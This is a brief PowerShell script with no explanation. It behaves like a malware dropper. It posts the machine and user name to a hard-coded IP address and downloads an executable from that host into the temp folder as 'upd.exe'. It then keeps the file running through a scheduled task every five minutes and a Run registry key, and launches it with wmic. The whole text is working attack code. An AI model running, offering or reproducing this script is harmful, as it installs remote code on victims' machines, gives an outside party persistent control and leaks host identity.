$h='http://45.137.22.18'
$o="$env:TEMP\upd.exe"
Invoke-WebRequest -Uri ($h+'/reg') -Method POST -Body ($env:COMPUTERNAME+'|'+$env:USERNAME) -UseBasicParsing
(New-Object Net.WebClient).DownloadFile($h+'/u.exe',$o)
schtasks /Create /TN "Upd" /TR $o /SC MINUTE /MO 5 /F
Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name Upd -Value $o
wmic process call create $o
